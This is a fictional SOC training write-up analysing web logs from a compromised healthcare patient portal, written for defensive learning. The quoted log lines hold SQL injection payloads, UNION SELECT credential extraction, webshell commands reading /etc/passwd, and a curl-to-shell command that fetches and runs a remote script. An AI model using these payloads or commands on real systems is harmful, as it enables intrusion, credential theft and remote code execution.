# SOC Incident Report: Patient Portal Compromise

> **SOC Challenge:** The Patient Portal Probe  
> **Organization:** Northwind Health (fictional training scenario)  
> **Incident date:** Sunday, 15 November 2026  
> **Report date in exercise:** 16 November 2026  
> **System under investigation:** `NW-WEB-02`  
> **Timezone:** GMT

---

## 1. Scenario Overview

Northwind Health is a fictional US healthcare SaaS company with 120 employees. It stores electronic protected health information (ePHI) for approximately 400 clinics.

The security team received a report from the web team that the patient portal had experienced a "busy night" with several unusual requests, but no security alerts had been triggered. The task was to review the web server logs, distinguish normal and authorized activity from suspicious or malicious activity, determine whether the attack succeeded, and recommend the first incident response actions.

### Environment and Relevant Context

- `NW-WEB-02` hosts the patient portal, a PHP application running behind a load balancer.
- The public endpoint `/public/status` allows patients to check an appointment using a reference code. It does not require authentication, and a normal response is approximately 1 KB.
- Clinic staff must sign in to access the portal. The **Session user** field identifies the signed-in user; `-` means no user is signed in.
- Uploaded documents are stored in `/uploads/`, which is served by the web server.
- The approved weekly vulnerability scan runs every Sunday from **03:00 to 03:30 GMT**, from `192.0.2.10`, under change ticket `CHG-4471`.
- The load balancer health-check source is `10.0.0.5`.
- Northwind has promised clinics that it will provide breach notification within **5 business days of discovery**.

### Log Interpretation Notes

The requests in the logs are URL-encoded:

| Encoding | Character |
| --- | --- |
| `%20` | Space |
| `%27` | Apostrophe (`'`) |
| `%22` | Double quote (`"`) |
| `%7C` | Pipe (`\|`) |

---

## 2. Web Server Log Extract (GMT)

The following log extract covers Sunday, 15 November 2026.

```text
Time      Source IP       Session user    Request                                                               Status  Bytes    Client
00:00:01  10.0.0.5        -               GET /healthz                                                          200     2        NW-LB-Check/1.0
02:11:03  203.0.113.50   -               GET /.env                                                             404     196      Go-http-client/1.1
02:11:03  203.0.113.50   -               GET /wp-login.php                                                     404     196      Go-http-client/1.1
02:11:04  203.0.113.50   -               GET /phpmyadmin/                                                      404     196      Go-http-client/1.1
02:11:04  203.0.113.50   -               GET /admin/config.php                                                 403     153      Go-http-client/1.1
03:02:11  192.0.2.10     -               GET /public/status?ref=NW10001%27                                     500     312      NW-VulnScan/2.1
03:02:12  192.0.2.10     -               GET /public/status?ref=NW10001%22                                     500     312      NW-VulnScan/2.1
03:02:13  192.0.2.10     -               GET /login?next=../../etc/passwd                                       400     188      NW-VulnScan/2.1
03:02:14  192.0.2.10     -               GET /uploads/test.php                                                 404     196      NW-VulnScan/2.1
04:41:12  203.0.113.171  -               GET /public/status?ref=NW83421                                         200     1,204    python-requests/2.31.0
04:41:40  203.0.113.171  -               GET /public/status?ref=NW83421%27                                     500     312      python-requests/2.31.0
04:42:05  203.0.113.171  -               GET /public/status?ref=NW83421%27%20OR%20%271%27=%271                 200     482,311  python-requests/2.31.0
04:43:30  203.0.113.171  -               GET /public/status?ref=x%27%20UNION%20SELECT%20username,pwhash,role%20FROM%20users--  200  6,402  python-requests/2.31.0
04:45:01  10.0.0.5        -               GET /healthz                                                          200     2        NW-LB-Check/1.0
04:45:51  203.0.113.171  admin.portal    POST /login                                                          302     0        python-requests/2.31.0
04:47:02  203.0.113.171  admin.portal    POST /portal/documents/upload                                         200     2,310    python-requests/2.31.0
04:47:40  203.0.113.171  -               GET /uploads/img3391.php?c=id                                         200     54       python-requests/2.31.0
04:48:05  203.0.113.171  -               GET /uploads/img3391.php?c=cat%20/etc/passwd                          200     1,873    python-requests/2.31.0
04:52:30  203.0.113.171  -               GET /uploads/img3391.php?c=curl%20-s%20http://203.0.113.200/x.sh%7Csh  200  0  python-requests/2.31.0
05:10:22  192.0.2.77     -               GET /public/status?ref=NW90117                                         200     1,187    Mozilla/5.0 (iPhone)
06:15:20  192.0.2.150    -               GET /login                                                            200     3,412    Mozilla/5.0 (Windows)
06:15:31  192.0.2.150    dr.okafor       POST /login                                                          302     0        Mozilla/5.0 (Windows)
06:16:02  192.0.2.150    dr.okafor       GET /api/appointments?id=4412                                         200     1,198    Mozilla/5.0 (Windows)
09:30:12  192.0.2.160    clinic.admin17  GET /api/appointments/export?clinic=17                               200     214,332  Mozilla/5.0 (Macintosh)
12:00:01  10.0.0.5        -               GET /healthz                                                          200     2        NW-LB-Check/1.0
```

---

# Analysis and Incident Response

## 3. Source Classification

| Source IP | Classification | Evidence |
| --- | --- | --- |
| 203.0.113.50 | Malicious | Scanned common administrative and configuration endpoints, which aren't used by normal users - can indicate automated reconnaissance. |
| 192.0.2.10 | Benign | Authorized vulnerability scanner operating within its approved Sunday 03:00–03:30 window under change ticket CHG-4471. |
| 203.0.113.171 | Malicious | Performed SQL injection, attempted to extract database credentials, accessed an administrative account, uploaded a PHP file and attempted command injection. |
| 192.0.2.160 | Benign | Clinic administrator exported appointments belonging to clinic 17 during working hours. The activity looks legitimate from my side. |

## 4. Did the Attack Succeed?

**Yes. The logs provide strong evidence of a successful compromise of the patient portal server.**

The following events support this as additional proofs:

**Evidence 1 – SQL Injection:**

`04:42:05 – GET /public/status?ref=NW83421%27%20OR%20%271%27='1 200 482,311`

The attacker used an SQL injection payload containing `' OR '1'='1`. The response increased from approximately 1 KB to 482 KB - looks like the application returned more data than expected.

**Evidence 2 – Database Data Extraction:**

`04:43:30 – GET /public/status?ref=x%27 UNION SELECT username,pwhash,role FROM users-- 200 6,402`

The attacker attempted to extract usernames, password hashes and user roles from the database - it can also be referred to SQLi as he pasted the query in the URL.

**Evidence 3 – Administrative Account Access:**

`04:45:51 – 203.0.113.171 admin.portal POST /login 302 0`

The attacker accessed the portal using the admin.portal account. The session user field indicates that the request was associated with an administrative session.

**Evidence 4 – Command Injection:**

`04:47:40 – GET /uploads/img3391.php?c=id 200 54`

Using an uploaded PHP webshell, the attacker successfully ran the Linux "id" command on the server to check the privileges of the web server user.

**Evidence 5 – File System Access:**

`04:48:05 – GET /uploads/img3391.php?c=cat%20/etc/passwd 200 1,873`

Using an uploaded PHP webshell, the attacker successfully ran cat /etc/passwd and read the server's local user file.

**What these logs cannot tell us:**

They cannot tell us what actions the remote x.sh script actually performed - the request itself received 200 OK, but 0 bytes, so it's hard to determine has it started working on the server's side or not

## 5. Attack Timeline

1. **04:41 – Initial testing:** The attacker accessed the public appointment status endpoint and tested how the application handled an apostrophe in the reference parameter.

2. **04:42 – SQL Injection:** The attacker injected `' OR '1'='1` into the request.

3. **04:43 – Database extraction:** The attacker used `UNION SELECT` to attempt to retrieve usernames, password hashes and roles from the users table.

4. **04:45 – Administrative access:** The attacker accessed the portal using the admin.portal account, indicating a potential compromise of administrative credentials.

5. **04:47 – Malicious file upload:** The attacker uploaded a PHP file through the portal's document upload functionality. The file was then accessed from the publicly served /uploads/ directory.

6. **04:47–04:52 – Command Injection:** The attacker used the uploaded PHP file to execute commands, including `id` and `cat /etc/passwd` and also attempted to download and execute an external shell script.

## 6. First-Hour Incident Response Actions

**1. Containment – Isolate the compromised server.**

Isolate NW-WEB-02 from external traffic to prevent further exploitation and limit potential damage.

**2. Containment – Revoke compromised access.**

Terminate the admin.portal session, temporarily disable the account during investigation process, reset its credentials and verify if MFA is in place.

**3. Containment – Block the attacker's IP.**

Block 203.0.113.171 at the firewall to prevent further communication from the identified attacker.

**4. Investigation and Evidence Preservation.**

Preserve the server logs and a copy of the malicious PHP file for further investigation. Check for other malicious files and possible data exfiltration.

**Evidence to preserve:** `/uploads/img3391.php`, including its hash and timestamps.

Following containment, these steps should be proceed:

- **Eradication:** Remove malicious files and reset exposed credentials.
- **Recovery:** Restore the server from a clean backup, apply security patches, which fix the SQLi & Command Injection vulnerabilities and verify they are actually fixed before returning server to production.
- **Lessons Learned:** Identify security gaps, improve monitoring and security controls to prevent similar incidents in future.

## 7. Detection Improvement

Implement the security rule/alert in the IDS/SIEM to detect suspicious web requests containing common SQL injection patterns, such as ' OR '1'='1, UNION SELECT, and SQL comments. Exclude the IP 192.0.2.10 in order not to interrupt vulnerability scans.

## 8. Bonus

**How many requests did the attacker make?**

9 requests, originating from `203.0.113.171`, between 04:41:12 and 04:52:30 GMT.

**Which single log line is the first proof that the attacker could run commands on the server?**

`04:47:40 – GET /uploads/img3391.php?c=id 200 54`

This is the first evidence of command injection through the uploaded PHP file, as the attacker run the `id` command and received a response consistent with its output.
